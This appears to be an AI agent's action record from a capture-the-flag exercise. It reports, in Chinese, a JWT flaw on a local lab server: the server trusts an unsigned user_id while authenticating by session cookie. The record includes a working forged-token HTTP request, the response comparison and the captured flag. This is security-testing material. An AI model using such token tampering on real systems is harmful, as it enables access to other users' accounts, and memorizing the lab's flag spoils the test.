# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## JWT user_id 字段服务端读取导致 flag 泄露\n\n**漏洞端点**: GET /dashboard\n\n**攻击原理**: 服务端在同时携带 JWT (auth_token) 和 session cookie 时，使用 session 进行身份认证（签名校验仅对 session 执行），但从 JWT payload 中读取 user_id 字段用于查询用户显示信息。即使 JWT 签名无效，只要 session 有效，服务端仍解析 JWT payload 中的 user_id 并据此查询数据库返回对应用户信息。\n\n**触发请求**:\n```\nGET /dashboard HTTP/1.1\nHost: 127.0.0.1:32797\nCookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAxOSwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.apURbQ.wnZfQk335h1JS3DqlgR_H5XUNws\n```\n\nJWT payload (user_id改为10019): `{\"username\":\"test\",\"user_id\":10019,\"user_type\":\"customer\"}`\n\n**响应差异**: Status 200, Size 1886 bytes (基线 1847 bytes)\n\n**Flag 内容**: `\u003ch5 class=\"card-title\"\u003eWelcome, Flag flag{795a8930-4d69-4e12-9bf0-d6dad2f990d6}\u003c/h5\u003e`\n\n**对照组**: 基线 JWT (user_id=10032) → \"Welcome, John Doe\" (1847 bytes)\n\n**验证**: 仅 user_id 字段变化即触发不同查询结果，username 字段改为其他值无效（返回400），user_type 改为 admin 无效（返回基线）。服务端仅从 JWT payload 提取 user_id 用于数据查询。","identifier":"jwt_userid_display_leak_flag","next_movements":[{"content":"JWT user_id 字段篡改成功获取 flag: flag{795a8930-4d69-4e12-9bf0-d6dad2f990d6}","id":"jwt_userid_flag_confirmed","op":"add"}]}
```

